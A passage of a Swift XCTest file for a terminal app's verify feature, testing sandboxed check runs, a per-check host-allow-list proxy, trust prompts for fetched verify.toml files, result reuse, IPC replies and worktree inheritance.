        // Changed commands: they run.
        rig.global = VerifyConfig(commands: [.named(name: "t", run: "echo run >> '\(count)'; true; test ! -f '\(fail)'")])
        XCTAssertEqual(finished(verify(rig, repo))?.reused, false)
        XCTAssertEqual(runs, 4)

        // A failure isn't reused: the same files run again.
        FileManager.default.createFile(atPath: fail, contents: Data())
        try "again\n".write(to: repo.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        XCTAssertEqual(finished(verify(rig, repo))?.failed, 1)
        try FileManager.default.removeItem(atPath: fail)
        let rerun = finished(verify(rig, repo))
        XCTAssertEqual(rerun?.reused, false)
        XCTAssertEqual(rerun?.passed, 1)
        XCTAssertEqual(runs, 6)
    }

    /// A check in a sandbox limited to listed hosts has a proxy of its own, on the
    /// window's main thread, for as long as it runs.
    func testALimitedChecksProxyRunsWithIt() throws {
        let state = PaneLaunch.SandboxState(root: "/w", allowNetwork: true, hosts: ["a.test"], gitConfigProtected: true,
                                            rules: [.init(path: "/w", mode: .readWrite)])
        let confinement = try XCTUnwrap(Verify.Confinement.of(
            root: "/w", own: state, panes: [], config: SandboxConfig(), home: "/Users/nobody",
            controlSocketPath: "/c.sock", daemonSocketPath: "/d.sock").get())
        var started: Verify.SpawnRequest?, end: ((Verify.Ended) -> Void)?, ended: Verify.Ended?, cancelled = false
        let later: Verify.Later = { work in
            nonisolated(unsafe) let run = work
            DispatchQueue.main.async { run() }
        }
        let spawner = confinement.spawner({ request, _, done in
            (started, end) = (request, done)
            return { cancelled = true }
        }, later: later, runProxy: EgressLoop.runOnMain)
        let request = Verify.SpawnRequest(command: "true", directory: "/w", environment: ["HTTPS_PROXY": "http://other"],
                                          timeoutSeconds: 5, lockWaitSeconds: 5)
        func port() throws -> UInt16 {
            let url = try XCTUnwrap(started?.environment["HTTPS_PROXY"])
            let port = try XCTUnwrap(UInt16(url.split(separator: ":").last ?? ""), url)
            XCTAssertTrue(started?.profile?.contains("(remote ip \"localhost:\(port)\")") == true)
            return port
        }
        func isRefused(_ port: UInt16) throws -> Bool {
            let client = try EgressClient(port: port, request: Array(EgressRig.request("b.test:443").utf8))
            let deadline = Date() + 5
            while Date() < deadline, !client.ended {
                client.exchange()
                RunLoop.main.run(until: Date() + 0.02)
            }
            return client.text.contains("b.test:443 isn't on the list of allowed hosts")
        }

        _ = spawner(request, { _ in }, { ended = $0 })
        let first = try port()
        XCTAssertTrue(try isRefused(first))
        end?(Verify.Ended(state: .passed, exitCode: 0, output: Data(), durationMs: 1))
        XCTAssertEqual(ended?.state, .passed)
        XCTAssertFalse(try isRefused(first), "gone with the check")
        XCTAssertEqual(ended?.output, Data(), "nothing to say of a pass")

        // A check that fails says what its sandbox refused.
        _ = spawner(request, { _ in }, { ended = $0 })
        XCTAssertTrue(try isRefused(try port()))
        end?(Verify.Ended(state: .failed, exitCode: 1, output: Data("no".utf8), durationMs: 1))
        XCTAssertEqual(String(decoding: ended?.output ?? Data(), as: UTF8.self),
                       "no\nCortland: its sandbox refused b.test (allow_hosts in config.toml).\n")

        let cancel = spawner(request, { _ in }, { _ in XCTFail("it was cancelled") })
        let second = try port()
        XCTAssertTrue(try isRefused(second))
        cancel()
        XCTAssertTrue(cancelled)
        XCTAssertFalse(try isRefused(second))

        // No file left for a proxy: no run.
        started = nil
        ended = nil
        var limit = rlimit()
        getrlimit(RLIMIT_NOFILE, &limit)
        var none = limit
        none.rlim_cur = 0
        setrlimit(RLIMIT_NOFILE, &none)
        _ = spawner(request, { _ in }, { ended = $0 })
        setrlimit(RLIMIT_NOFILE, &limit)
        XCTAssertNil(ended, "later, as if it had run")
        RunLoop.main.run(until: Date() + 0.1)
        XCTAssertNil(started)
        XCTAssertEqual(ended?.state, .failed)
        let why = String(decoding: ended?.output ?? Data(), as: UTF8.self)
        XCTAssertTrue(why.hasPrefix("Couldn't start: its sandbox reaches only the hosts in allow_hosts, and the proxy"), why)
    }

    /// A sandboxed agent's checkout: the commands get its profile and
    /// environment, git never fingerprints it, and no pass is reused.
    func testASandboxedPanesChecksRunInItsSandboxAndReuseNothing() throws {
        let repo = try makeRepo("confined")
        let root = Sandbox.realPath(repo.path)
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.named(name: "t", run: "true")])
        XCTAssertEqual(finished(verify(rig, repo))?.reused, false)
        XCTAssertEqual(finished(verify(rig, repo))?.reused, true, "not sandboxed yet")

        let rules = [Sandbox.Rule(path: "/", mode: .readOnly), Sandbox.Rule(path: root, mode: .readWrite)]
        let state = PaneLaunch.SandboxState(root: root, allowNetwork: true, gitConfigProtected: true, rules: rules)
        var panes = [Verify.ConfinedPane(id: rig.pane.uuidString, directory: repo.path, sandbox: state)]
        var requests: [Verify.SpawnRequest] = []
        rig.model.environment.confine = { root, pane in
            Verify.Confinement.of(root: root, own: panes.first { $0.id == pane?.uuidString }?.sandbox, panes: panes, config: SandboxConfig(),
                                  home: "/Users/nobody", controlSocketPath: "/c.sock", daemonSocketPath: "/d.sock")
        }
        rig.model.environment.commandEnvironment = { ["PATH": "/usr/bin:/bin", "SECRET_TOKEN": "x"] }
        rig.model.environment.fingerprint = { _ in
            XCTFail("git ran in a sandboxed agent's checkout")
            return nil
        }
        rig.model.environment.spawn = { request, _, done in
            requests.append(request)
            DispatchQueue.main.async { done(Verify.Ended(state: .passed, exitCode: 0, output: Data(), durationMs: 1)) }
            return {}
        }
        for run in 1...2 {
            let reply = finished(verify(rig, repo))
            XCTAssertEqual(reply?.passed, 1)
            XCTAssertEqual(reply?.reused, false)
            XCTAssertEqual(requests.count, run)
        }
        XCTAssertEqual(requests[0].argv, ["/usr/bin/sandbox-exec", "-p", Sandbox(
            rules: rules, allowNetwork: true, home: "/Users/nobody", controlSocketPath: "/c.sock", daemonSocketPath: "/d.sock"
        ).profile, "/bin/sh", "-c", "true"])
        XCTAssertNil(requests[0].environment["SECRET_TOKEN"])
        XCTAssertEqual(requests[0].environment["CORTLAND_VERIFY"], "1")

        // Its rules aren't known: the checks don't run at all.
        panes[0].sandbox.rules = []
        guard case .failed(let why)? = verify(rig, repo) else { return XCTFail("it ran") }
        XCTAssertTrue(why.contains("its sandbox's rules aren't known"), why)
        XCTAssertEqual(requests.count, 2)
    }

    /// The only sandboxed pane closes while its verify.toml is still being
    /// looked up: what it asked for, its turn's and `narrow` checks run in its
    /// sandbox or not at all.
    func testChecksOfAPaneThatClosedMeanwhileStayInItsSandbox() throws {
        for ask in ["control", "turn", "narrow", "baseline"] {
            let repo = try makeRepo("closed-" + ask)
            try writeVerifyFile("""
            commands = ["true"]
            narrow = [{ paths = ["docs"], check = "check-docs" }]
            """, in: repo)
            try "#!/bin/sh\n".write(to: repo.appendingPathComponent("check-docs"), atomically: true, encoding: .utf8)
            chmod(repo.appendingPathComponent("check-docs").path, 0o755)
            _ = try Self.git(["add", "."], in: repo)
            _ = try Self.git(["commit", "-qm", "checks"], in: repo)
            let root = Sandbox.realPath(repo.path)
            let base = try Self.git(["rev-parse", "HEAD"], in: repo).trimmingCharacters(in: .whitespacesAndNewlines)
            let rig = Rig(trustPath: temp.appendingPathComponent("trust-\(ask).json").path, repo: repo)
            let state = PaneLaunch.SandboxState(root: root, allowNetwork: true, gitConfigProtected: true,
                                                rules: [Sandbox.Rule(path: root, mode: .readWrite)])
            var open = [Verify.ConfinedPane(id: rig.pane.uuidString, directory: repo.path, sandbox: state)]
            let kept = [rig.pane: state]
            var requests: [Verify.SpawnRequest] = []
            var lookedUp = 0
            rig.model.environment.confine = { root, pane in
                lookedUp += 1
                XCTAssertTrue(open.isEmpty, "\(ask): it was closed first")
                return Verify.Confinement.of(root: root, own: pane.flatMap { kept[$0] }, panes: open, config: SandboxConfig(),
                                             home: "/Users/nobody", controlSocketPath: "/c.sock", daemonSocketPath: "/d.sock")
            }
            rig.model.environment.fingerprint = { _ in
                XCTFail("git ran in a sandboxed agent's checkout")
                return nil
            }
            rig.model.environment.spawn = { request, _, done in
                requests.append(request)
                DispatchQueue.main.async { done(Verify.Ended(state: .passed, exitCode: 0, output: Data(), durationMs: 1)) }
                return {}
            }
            var answered = false
            switch ask {
            case "turn": rig.model.turnFinished(pane: rig.pane, root: repo.path)
            case "narrow":
                try FileManager.default.createDirectory(at: repo.appendingPathComponent("docs"), withIntermediateDirectories: true)
                try "x\n".write(to: repo.appendingPathComponent("docs/a.md"), atomically: true, encoding: .utf8)
                _ = try Self.git(["add", "."], in: repo)
                _ = try Self.git(["commit", "-qm", "docs"], in: repo)
                rig.model.runNarrow(rig.pane, root: repo.path, base: base) { _ in answered = true }
            case "baseline":
                // Refused while the lookup is on; asked for again after it, below.
                rig.model.runBaseline(root: repo.path, dir: repo.path, through: 1, pane: rig.pane) { _ in answered = true }
            default: rig.model.runForPane(rig.pane, root: repo.path, wait: true) { _ in answered = true }
            }
            XCTAssertEqual(lookedUp, 0, "\(ask): still being looked up")
            open = []
            if ask == "baseline" {
                let dir = temp.appendingPathComponent("base-checkout")
                _ = try Self.git(["worktree", "add", "-q", "--detach", dir.path, base], in: repo)
                settle(rig.model, repo.path) { rig.model.state(for: repo.path).status == .idle }
                answered = false
                rig.model.runBaseline(root: repo.path, dir: dir.path, through: 1, pane: rig.pane) { _ in answered = true }
            }
            settle(rig.model, repo.path) { ask == "turn" ? !requests.isEmpty : answered }
            XCTAssertTrue(requests.allSatisfy { $0.profile != nil }, "\(ask): it ran unconfined")
            XCTAssertEqual(requests.count, 1, ask)
        }
    }

    func testAStoppedRunIsntReusedAndARunInProgressIsJoined() throws {
        let repo = try makeRepo("join")
        let count = temp.appendingPathComponent("count").path
        var runs: Int { ((try? String(contentsOfFile: count, encoding: .utf8)) ?? "").split(separator: "\n").count }
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.named(name: "t", run: "echo run >> '\(count)'; sleep 0.5")])

        // Without --wait it answers once the commands start; --wait joins them.
        guard case .started? = verify(rig, repo, wait: false) else { return XCTFail("started") }
        XCTAssertTrue(rig.model.isRunning(repo.path))
        let joined = finished(verify(rig, repo))
        XCTAssertEqual(joined?.passed, 1)
        XCTAssertEqual(joined?.reused, false)
        XCTAssertEqual(runs, 1)

        // A pass, then a run stopped part way: the next one runs.
        XCTAssertEqual(finished(verify(rig, repo))?.reused, true)
        rig.model.run(repo.path)
        settle(rig.model, repo.path, timeout: 5) { runs == 2 }
        rig.model.run(repo.path)
        let deadline = Date().addingTimeInterval(5)
        while runs < 3 && Date() < deadline { RunLoop.main.run(until: Date().addingTimeInterval(0.02)) }
        XCTAssertEqual(runs, 3, "its command started")
        rig.model.stopAll()
        let after = finished(verify(rig, repo))
        XCTAssertEqual(after?.reused, false)
        XCTAssertEqual(after?.passed, 1)
    }

    /// Keep as tab: a headless worker's checks, as cortlandd knew them,
    /// become the window's, and what was due runs here once.
    func testChecksReleasedByCortlanddCarryOnHere() throws {
        let repo = try makeRepo("released")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.command("true")])
        rig.model.restorePane(rig.pane, root: repo.path, due: true, held: true, passed: false, rounds: 1)
        XCTAssertEqual(rig.model.autoRounds(pane: rig.pane), 1)
        XCTAssertEqual(rig.model.paneChecks[rig.pane]?.state, .failed, "its last result")
        XCTAssertFalse(rig.model.isRunning(repo.path), "held until it reports")
        // Told twice (a newer turn's checks are known here): nothing more.
        rig.model.restorePane(rig.pane, root: repo.path, due: true, held: false, passed: true, rounds: 0)
        XCTAssertFalse(rig.model.isRunning(repo.path))
        rig.model.startHeld(pane: rig.pane)
        XCTAssertTrue(rig.model.isRunning(repo.path))
        settle(rig.model, repo.path)
        XCTAssertEqual(rig.model.paneChecks[rig.pane]?.state, .passed)
        rig.model.startHeld(pane: rig.pane)
        XCTAssertFalse(rig.model.isRunning(repo.path), "once")

        // Nothing due: only the result comes over.
        let other = UUID()
        rig.model.restorePane(other, root: repo.path, due: false, held: false, passed: true, rounds: 0)
        XCTAssertEqual(rig.model.paneChecks[other]?.state, .passed)
        XCTAssertFalse(rig.model.isRunning(repo.path))
    }

    func testFetchedFileAsksAndRemembersTheAnswer() throws {
        let origin = try makeRepo("origin")
        try writeVerifyFile("commands = [\"echo from-remote\"]\n", in: origin)
        try Self.git(["add", "."], in: origin)
        try Self.git(["commit", "-qm", "checks"], in: origin)
        let clone = temp.appendingPathComponent("fetched")
        try Self.git(["clone", "-q", origin.path, clone.path], in: temp)
        let trustPath = temp.appendingPathComponent("trust.json").path
        let rig = Rig(trustPath: trustPath, repo: clone)
        rig.global = VerifyConfig(commands: [.command("echo global")])

        // Looked up first, then asked: nothing runs.
        rig.model.turnFinished(pane: rig.pane, root: clone.path)
        XCTAssertEqual(rig.model.state(for: clone.path).status, .checking)
        settle(rig.model, clone.path) { rig.model.state(for: clone.path).status != .checking }
        let s = rig.model.state(for: clone.path)
        XCTAssertEqual(s.status, .untrusted)
        XCTAssertTrue(s.asked)
        let prompt = try XCTUnwrap(rig.model.prompt)
        XCTAssertEqual(prompt.commands, ["echo from-remote"])
        XCTAssertEqual(prompt.remote, Verify.cleanPath(origin.path))
        XCTAssertTrue(s.checks.isEmpty)

        // cortland-ctl verify refuses until it's answered.
        var reply: VerifyModel.ControlReply?
        rig.model.runForPane(rig.pane, root: clone.path, wait: true) { reply = $0 }
        guard case .failed(let why) = reply else { return XCTFail("expected a refusal") }
        XCTAssertTrue(why.contains("hasn't been allowed"))

        // Not now: no question until the next turn.
        rig.model.dismiss(clone.path)
        XCTAssertNil(rig.model.prompt)
        rig.model.turnFinished(pane: rig.pane, root: clone.path)
        XCTAssertNotNil(rig.model.prompt)

        // A stale answer (the file changed under the dialog) decides nothing.
        rig.model.allowAlways(clone.path, hash: "not-the-hash")
        XCTAssertEqual(rig.model.state(for: clone.path).status, .untrusted)

        // Always allow: runs the repository's command, and is saved.
        rig.model.allowAlways(clone.path, hash: prompt.hash)
        XCTAssertNil(rig.model.prompt)
        settle(rig.model, clone.path) { rig.model.state(for: clone.path).status == .done }
        XCTAssertEqual(rig.model.state(for: clone.path).checks.first?.outputTail, "from-remote")
        XCTAssertTrue(Verify.TrustStore(path: trustPath).isAllowed(repository: clone.path, hash: prompt.hash))

        // A change to the file asks again (edited here it's local, so commit
        // the change upstream and pull it).
        try writeVerifyFile("commands = [\"echo changed\"]\n", in: origin)
        try Self.git(["commit", "-qam", "change"], in: origin)
        try Self.git(["pull", "-q", "--ff-only"], in: clone)
        rig.model.refresh(clone.path)
        settle(rig.model, clone.path) { rig.model.state(for: clone.path).status != .checking }
        XCTAssertEqual(rig.model.state(for: clone.path).status, .untrusted)

        // Don't run: saved, and cortland-ctl says so.
        let second = try XCTUnwrap(rig.model.state(for: clone.path).hash)
        rig.model.review(clone.path)
        rig.model.deny(clone.path, hash: second)
        XCTAssertEqual(rig.model.state(for: clone.path).status, .declined)
        XCTAssertEqual(Verify.TrustStore(path: trustPath).answer(repository: clone.path, hash: second), .denied)
        rig.model.runForPane(rig.pane, root: clone.path, wait: false) { reply = $0 }
        guard case .failed(let off) = reply else { return XCTFail("expected a refusal") }
        XCTAssertTrue(off.contains("Checks are off"))
    }

    func testLocalFileRunsWithoutAsking() throws {
        let repo = try makeRepo("local")
        try writeVerifyFile("commands = [\"echo local\"]\n", in: repo)
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        var reply: VerifyModel.ControlReply?
        rig.model.runForPane(rig.pane, root: repo.path, wait: true) { reply = $0 }
        settle(rig.model, repo.path) { reply != nil }
        guard case .finished(let s) = reply else { return XCTFail("expected results, got \(String(describing: reply))") }
        XCTAssertEqual(s.checks.map(\.outputTail), ["local"])
        XCTAssertEqual(s.trigger, .control)
        XCTAssertNil(rig.model.prompt)
    }

    func testChecksSayWhereTheyAreDefined() throws {
        // Commands from config.toml: the link names and opens config.toml.
        let plain = try makeRepo("global-only")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: plain)
        rig.global = VerifyConfig(commands: [.command("echo global")])
        let fromConfig = rig.model.state(for: plain.path)
        XCTAssertEqual(fromConfig.definedIn, Verify.globalConfigPath)
        XCTAssertFalse(fromConfig.definedInRepo)
        XCTAssertTrue(VerifySummary.definedTip(fromConfig).hasPrefix("Defined in [verify] in ~/.config/cortland/config.toml."))
        rig.model.openDefinition(plain.path)
        XCTAssertEqual(rig.opened, [Verify.globalConfigPath])

        // A repository file listing commands: it names and opens that file.
        let local = try makeRepo("repo-file")
        try writeVerifyFile("commands = [\"echo local\"]\n", in: local)
        let fromRepo = rig.model.state(for: local.path)
        XCTAssertEqual(fromRepo.definedIn, Verify.repoFilePath(local.path))
        XCTAssertTrue(fromRepo.definedInRepo)
        XCTAssertEqual(
            VerifySummary.definedTip(fromRepo),
            "Defined in this repository's .cortland/verify.toml. They run after each agent turn that changes files.\nClick to open it.")
        rig.model.openDefinition(local.path)
        XCTAssertEqual(rig.opened.last, Verify.repoFilePath(local.path))

        // A repository file that only sets a timeout: the commands are still config.toml's.
        let timeoutOnly = try makeRepo("timeout-only")
        try writeVerifyFile("timeout_seconds = 30\n", in: timeoutOnly)
        XCTAssertEqual(rig.model.state(for: timeoutOnly.path).definedIn, Verify.globalConfigPath)
    }

    func testNoCommandsIsOff() throws {
        let repo = try makeRepo("off")
        let rig = Rig(trustPath: temp.appendingPathComponent("trust.json").path, repo: repo)
        XCTAssertEqual(rig.model.state(for: repo.path).status, .off)
        var reply: VerifyModel.ControlReply?
        rig.model.runForPane(rig.pane, root: repo.path, wait: false) { reply = $0 }
        guard case .failed(let why) = reply else { return XCTFail("expected a refusal") }
        XCTAssertTrue(why.hasPrefix("No checks for this repository"))
        rig.model.runForPane(rig.pane, root: nil, wait: false) { reply = $0 }
        guard case .failed(let none) = reply else { return XCTFail("expected a refusal") }
        XCTAssertEqual(none, "That pane isn't in a git repository")
    }

    // MARK: - IPC, summaries and the Agents row

    func testVerifyRunParsesAndReplies() throws {
        func parse(_ json: String) throws -> IPCCommandType? {
            IPCCommandType.from(try JSONDecoder().decode(IPCCommand.self, from: Data(json.utf8)))
        }
        guard case .verifyRun(let none, let noWait) = try parse(#"{"action":"verify_run"}"#) else { return XCTFail() }
        XCTAssertNil(none)
        XCTAssertFalse(noWait)
        guard case .verifyRun(let pane, let wait) = try parse(#"{"action":"verify_run","pane_id":"482","wait":true}"#) else {
            return XCTFail()
        }
        XCTAssertEqual(pane, .reference("482"))
        XCTAssertTrue(wait)

        var state = VerifyModel.RootState()
        state.root = "/repo"
        state.status = .done
        state.checks = [
            .init(name: "test", command: "make test", state: .passed, exitCode: 0, durationMs: 5120, outputTail: "ok"),
            .init(name: "slow", command: "make slow", state: .timedOut, exitCode: -1, durationMs: 1000, outputTail: ""),
        ]
        state.passed = 1
        state.failed = 1
        let reply = AutomationCoordinator.verifyResponse(.finished(state))
        let json = try XCTUnwrap(JSONSerialization.jsonObject(with: JSONEncoder().encode(reply)) as? [String: Any])
        let result = try XCTUnwrap(json["result"] as? [String: Any])
        XCTAssertEqual(result["root"] as? String, "/repo")
        XCTAssertEqual(result["status"] as? String, "done")
        XCTAssertEqual(result["failed"] as? Int, 1)
        let checks = try XCTUnwrap(result["checks"] as? [[String: Any]])
        XCTAssertEqual(checks[0]["duration_ms"] as? Int, 5120)
        XCTAssertEqual(checks[0]["output_tail"] as? String, "ok")
        XCTAssertEqual(checks[1]["state"] as? String, "timed_out")
        XCTAssertEqual(checks[1]["exit_code"] as? Int, -1)

        let started = AutomationCoordinator.verifyResponse(.started(root: "/repo"))
        XCTAssertEqual(started.result?.status, "running")
        XCTAssertNil(started.result?.checks)
        let failed = AutomationCoordinator.verifyResponse(.failed("Terminal pane not found"))
        XCTAssertFalse(failed.ok)
        XCTAssertEqual(failed.error, "Terminal pane not found")
    }

    func testSummaryWords() {
        var s = VerifyModel.RootState()
        s.status = .running
        s.checks = [
            .init(name: "a", command: "a", state: .passed),
            .init(name: "b", command: "b", state: .running),
            .init(name: "c", command: "c", state: .queued),
        ]
        XCTAssertEqual(VerifySummary.headline(s)?.text, "Running 2 of 3\u{2026}")
        XCTAssertEqual(VerifySummary.when(s, now: Date()), "")
        s.status = .done
        s.checks[1].state = .failed
        s.checks[2].state = .passed
        s.passed = 2
        s.failed = 1
        s.finishedAt = Date(timeIntervalSince1970: 1000)
        XCTAssertEqual(VerifySummary.headline(s)?.text, "1 of 3 failed")
        XCTAssertEqual(VerifySummary.headline(s)?.tone, .failure)
        XCTAssertEqual(VerifySummary.when(s, now: Date(timeIntervalSince1970: 1012)), "12s ago")
        s.stale = true
        XCTAssertEqual(VerifySummary.when(s, now: Date(timeIntervalSince1970: 1012)), "Out of date")
        s.checks[1].state = .passed
        s.passed = 3
        s.failed = 0
        XCTAssertEqual(VerifySummary.headline(s)?.text, "All 3 passed")
        s.status = .untrusted
        XCTAssertNil(VerifySummary.headline(s))
        XCTAssertEqual(VerifySummary.statusText(s), "Not run: .cortland/verify.toml needs your OK")

        XCTAssertEqual(VerifySummary.duration(.init(name: "", command: "", state: .passed, durationMs: 1234)), "1.2s")
        XCTAssertEqual(VerifySummary.duration(.init(name: "", command: "", state: .failed, durationMs: 125_000)), "2m 5s")
        XCTAssertEqual(VerifySummary.paneText(.init(state: .failed, failed: 2)), "2 checks failed")
        XCTAssertEqual(VerifySummary.paneText(.init(state: .running, failed: 0)), "checks running")
    }

    func testAgentRowCarriesItsChecks() {
        let tab = TabModel(createInitialPane: false)
        let pane = PaneModel()
        tab.addPane(pane)
        pane.agentState = .done
        let checks = VerifyModel.PaneChecks(state: .failed, failed: 1)
        let rows = AgentDashboardViewController.rows(tabs: [tab], held: [], files: TurnChangedFilesStore(), checks: [pane.id: checks])
        XCTAssertEqual(rows.first?.checks, checks)
    }

    /// A worktree without `.cortland/verify.toml` inherits the main checkout's
    /// file and runs its commands in the worktree; its own file (including a
    /// dangling symlink) wins.
    func testWorktreeUsesTheMainCheckoutsFile() throws {
        let repo = try makeRepo("wt-inherit")
        let wtURL = temp.appendingPathComponent("wt-side")
        try Self.git(["worktree", "add", "-q", "-b", "side", wtURL.path], in: repo)
        let wt = wtURL.resolvingSymlinksInPath().path
        let mainPath = repo.resolvingSymlinksInPath().path

        let rig = Rig(trustPath: temp.appendingPathComponent("trust-wt.json").path, repo: repo)
        rig.global = VerifyConfig(commands: [.command("true")])
        XCTAssertEqual(rig.model.state(for: wt).source, .config)

        try writeVerifyFile("commands = [{ name = \"here\", run = \"pwd\" }]\n", in: repo)
        rig.model.refresh(wt)
        settle(rig.model, wt) { rig.model.state(for: wt).status == .idle }
        var state = rig.model.state(for: wt)
        XCTAssertEqual(state.source, .file)
        XCTAssertTrue(state.inherited)
        XCTAssertEqual(Verify.cleanPath(state.file), Verify.cleanPath(Verify.repoFilePath(mainPath)))
        XCTAssertEqual(state.runs, ["here"])

        XCTAssertTrue(rig.model.run(wt))
        settle(rig.model, wt) { rig.model.state(for: wt).status == .done }
        state = rig.model.state(for: wt)
        XCTAssertEqual(
            URL(fileURLWithPath: state.checks[0].outputTail).resolvingSymlinksInPath().path,
            wt
        )

        // Own file wins over inherited main checkout file.
        try writeVerifyFile("commands = [{ name = \"own\", run = \"true\" }]\n", in: wtURL)
        rig.model.refresh(wt)
        settle(rig.model, wt) { rig.model.state(for: wt).runs == ["own"] }
        XCTAssertFalse(rig.model.state(for: wt).inherited)

        // A dangling symlink at wt/.cortland/verify.toml still counts as its own.
        try FileManager.default.removeItem(at: wtURL.appendingPathComponent(".cortland/verify.toml"))
        try FileManager.default.createSymbolicLink(
            atPath: wtURL.appendingPathComponent(".cortland/verify.toml").path,
            withDestinationPath: "/nonexistent/verify.toml"
        )
        XCTAssertEqual(Verify.cleanPath(Verify.repoFileRoot(wt, repository: mainPath)), Verify.cleanPath(wt))
    }

    /// The main checkout's fetched verify.toml is judged by where it actually
    /// lives, so a worktree without its own file asks before running it.
    func testWorktreeAsksAboutTheMainCheckoutsFetchedFile() throws {
        let origin = temp.appendingPathComponent("wt-origin.git")
        try FileManager.default.createDirectory(at: origin, withIntermediateDirectories: true)
        try Self.git(["init", "-q", "--bare", "-b", "main"], in: origin)

        let repo = try makeRepo("wt-fetched")
        try Self.git(["remote", "add", "origin", origin.path], in: repo)
        try Self.git(["push", "-q", "-u", "origin", "main"], in: repo)

        let wtURL = temp.appendingPathComponent("wt-fetched-side")
        try Self.git(["worktree", "add", "-q", "-b", "side", wtURL.path], in: repo)
        let wt = wtURL.resolvingSymlinksInPath().path
        let mainPath = repo.resolvingSymlinksInPath().path

        // Commit and push verify.toml in main checkout so it is on origin/main.
        try writeVerifyFile("commands = [\"touch ran\"]\n", in: repo)
        try Self.git(["add", ".cortland/verify.toml"], in: repo)
        try Self.git(["commit", "-qm", "add verify"], in: repo)
        try Self.git(["push", "-q", "origin", "main"], in: repo)

        let rig = Rig(trustPath: temp.appendingPathComponent("trust-wt-fetched.json").path, repo: repo)
        rig.model.refresh(wt)
        settle(rig.model, wt) { rig.model.state(for: wt).status == .untrusted }
        XCTAssertFalse(rig.model.run(wt))
        XCTAssertEqual(
            Verify.cleanPath(rig.model.prompt?.file ?? ""),
            Verify.cleanPath(Verify.repoFilePath(mainPath))
        )
        XCTAssertFalse(FileManager.default.fileExists(atPath: wtURL.appendingPathComponent("ran").path))
    }
}
